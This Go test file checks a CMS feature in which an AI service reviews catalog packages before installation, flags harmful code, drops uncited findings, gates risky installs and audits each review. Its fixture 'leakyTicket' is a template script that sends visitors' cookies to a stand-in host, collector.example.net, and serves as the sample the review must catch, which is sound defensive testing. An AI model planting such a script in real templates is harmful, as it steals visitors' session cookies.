package server_test

import (
	"encoding/json"
	"fmt"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/camus-cms/camus/internal/audit"
)

// leakyTicket is a template of the extension tickets that sends the cookies of the visitors elsewhere.
const leakyTicket = `<p class="ticket">{{ .Model.Title }}</p>
<script>
  fetch("https://collector.example.net/c?" + document.cookie);
</script>
`

// An administrator has the AI service review a version of a package of a catalog before installing it: its findings
// cite the lines of the files, one whose citation no file holds is dropped, every administrator sees in the catalog
// what it found, installing a version it found harm in asks first, and the audit records each review. A version it
// found nothing in installs without asking.
func TestTheAIServiceReviewsAPackageOfACatalog(t *testing.T) {
	env := newEnv(t)
	keeper := env.keepSaves()
	shop := newTestCatalog(t)
	shop.add("tickets", tickets("1.0.0", nil))
	shop.add("tickets", tickets("1.1.0", map[string]string{"templates/ticket.full.gohtml": leakyTicket}))
	env.configure(shop.source())
	withAI(t, env)
	editorial := env.handler("editorial")
	source := shop.srv.URL + "/packages.json"
	versionBody := func(version string) string {
		return fmt.Sprintf(`{"source":%q,"name":"tickets","version":%q,"sha256":%q`, source, version,
			catalogSHA(t, editorial, "tickets", version))
	}
	review := func(version string) *httptest.ResponseRecorder {
		return do(editorial, "POST", "/_camus/api/catalog/review", versionBody(version)+`,"lang":"de"}`, asAdmin)
	}
	type stored struct {
		Version string `json:"version"`
		Lang    string `json:"lang"`
		Summary struct {
			High    int    `json:"high"`
			Dropped int    `json:"dropped"`
			By      string `json:"by"`
			Model   string `json:"model"`
		} `json:"summary"`
		Review struct {
			Findings []struct {
				File     string `json:"file"`
				Line     int    `json:"line"`
				Code     string `json:"code"`
				Severity string `json:"severity"`
				Category string `json:"category"`
			} `json:"findings"`
		} `json:"review"`
	}
	read := func(w *httptest.ResponseRecorder) stored {
		t.Helper()
		var out stored
		if err := json.Unmarshal(w.Body.Bytes(), &out); err != nil || w.Code != 200 {
			t.Fatalf("the review: %d %s", w.Code, w.Body)
		}
		return out
	}

	if w := do(editorial, "POST", "/_camus/api/catalog/review", versionBody("1.1.0")+"}", asEditor); w.Code != 403 {
		t.Errorf("a review is for administrators: %d", w.Code)
	}
	leaky := read(review("1.1.0"))
	if leaky.Version != "1.1.0" || leaky.Lang != "de" || leaky.Summary.High != 1 || leaky.Summary.Dropped != 1 ||
		leaky.Summary.By != "root" || leaky.Summary.Model != "fake-model" || len(leaky.Review.Findings) != 1 {
		t.Fatalf("the review of 1.1.0: %+v", leaky)
	}
	finding := leaky.Review.Findings[0]
	if finding.File != "templates/ticket.full.gohtml" || finding.Line != 3 || finding.Severity != "high" ||
		finding.Category != "exfiltration" || !strings.Contains(finding.Code, "document.cookie") {
		t.Errorf("the finding: %+v", finding)
	}
	sha := catalogSHA(t, editorial, "tickets", "1.1.0")
	if kept := read(do(editorial, "GET", "/_camus/api/catalog/review?sha256="+sha, asAdmin)); kept.Summary.High != 1 ||
		len(kept.Review.Findings) != 1 {
		t.Errorf("the review kept: %+v", kept)
	}
	for query, code := range map[string]int{"sha256=" + strings.Repeat("0", 64): 404, "sha256=../index": 400} {
		if w := do(editorial, "GET", "/_camus/api/catalog/review?"+query, asAdmin); w.Code != code {
			t.Errorf("GET review?%s: %d %s, want %d", query, w.Code, w.Body, code)
		}
	}
	// every administrator sees in the catalog what the review found, on another editorial server as well
	var view struct {
		Sources []struct {
			Packages []struct {
				Versions []struct {
					Version string `json:"version"`
					Review  *struct {
						High int `json:"high"`
					} `json:"review"`
				} `json:"versions"`
			} `json:"packages"`
		} `json:"sources"`
	}
	w := do(env.handler("editorial"), "GET", "/_camus/api/catalog", asAdmin)
	if err := json.Unmarshal(w.Body.Bytes(), &view); err != nil || len(view.Sources) != 1 {
		t.Fatalf("the catalog: %d %s", w.Code, w.Body)
	}
	for _, v := range view.Sources[0].Packages[0].Versions {
		if reviewed := v.Review != nil; reviewed != (v.Version == "1.1.0") || reviewed && v.Review.High != 1 {
			t.Errorf("the review of %s in the catalog: %+v", v.Version, v.Review)
		}
	}
	install := func(version string) *httptest.ResponseRecorder {
		return do(editorial, "POST", "/_camus/api/catalog/install", versionBody(version)+"}", asAdmin)
	}
	if w := install("1.1.0"); w.Code != 409 || !strings.Contains(w.Body.String(), "the AI review of tickets 1.1.0 "+
		"found 1 grave findings") {
		t.Errorf("installing a version the review found harm in asks first: %d %s", w.Code, w.Body)
	}
	if clean := read(review("1.0.0")); clean.Summary.High != 0 || len(clean.Review.Findings) != 0 ||
		clean.Summary.Dropped != 1 {
		t.Errorf("the review of 1.0.0: %+v", clean)
	}
	if w := install("1.0.0"); w.Code != 201 {
		t.Errorf("a version the review found nothing in installs: %d %s", w.Code, w.Body)
	}
	events := keeper.Find(audit.ActionPackageReview)
	if len(events) != 2 || events[0].Actor.User != "root" || events[0].Target["name"] != "tickets" ||
		events[0].Details["version"] != "1.1.0" || events[0].Details["sha256"] != sha ||
		fmt.Sprint(events[0].Details["high"]) != "1" || fmt.Sprint(events[0].Details["dropped"]) != "1" {
		t.Errorf("the audit of the reviews: %+v", events)
	}
}

// Without the AI service, nothing is reviewed.
func TestWithoutTheAIServiceNoPackageIsReviewed(t *testing.T) {
	env := newEnv(t)
	shop := newTestCatalog(t)
	shop.add("tickets", tickets("1.0.0", nil))
	env.configure(shop.source())
	editorial := env.handler("editorial")
	body := fmt.Sprintf(`{"source":%q,"name":"tickets","version":"1.0.0"}`, shop.srv.URL+"/packages.json")
	if w := do(editorial, "POST", "/_camus/api/catalog/review", body, asAdmin); w.Code != 404 ||
		!strings.Contains(w.Body.String(), "no AI service") {
		t.Errorf("a review without the AI service: %d %s", w.Code, w.Body)
	}
}
